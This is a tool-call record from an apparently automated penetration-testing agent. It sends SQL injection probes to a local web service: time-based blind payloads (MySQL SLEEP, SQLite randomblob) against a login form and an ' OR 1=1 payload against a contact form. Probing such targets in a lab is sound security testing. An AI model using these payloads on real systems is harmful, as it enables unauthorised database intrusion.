# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"sqli_time_mysql","params":{"body":"username=admin%27+AND+SLEEP(3)--+-\u0026password=x","content-type":"application/x-www-form-urlencoded","max-body-size":1200,"method":"POST","redirect-times":0,"timeout":20,"url":"http://127.0.0.1:33002/login.php"},"reason":"MySQL 时间盲注探测 login","tool_name":"do_http_request"},{"identifier":"sqli_time_sqlite","params":{"body":"username=admin%27+AND+1%3Drandomblob(100000000)--+-\u0026password=x","content-type":"application/x-www-form-urlencoded","max-body-size":1200,"method":"POST","redirect-times":0,"timeout":25,"url":"http://127.0.0.1:33002/login.php"},"reason":"SQLite 时间盲注探测 login","tool_name":"do_http_request"},{"identifier":"contact_baseline","params":{"body":"name=tester\u0026email=t%40t.com\u0026message=hello","content-type":"application/x-www-form-urlencoded","max-body-size":2500,"method":"POST","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33002/contact.php"},"reason":"contact.php 正常提交基线","tool_name":"do_http_request"},{"identifier":"contact_sqli","params":{"body":"name=%27+OR+1%3D1--+-\u0026email=a%40a.com\u0026message=hi","content-type":"application/x-www-form-urlencoded","max-body-size":2500,"method":"POST","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33002/contact.php"},"reason":"contact.php SQLi 探测","tool_name":"do_http_request"}],"identifier":"time_based_sqli_and_contact"}
```

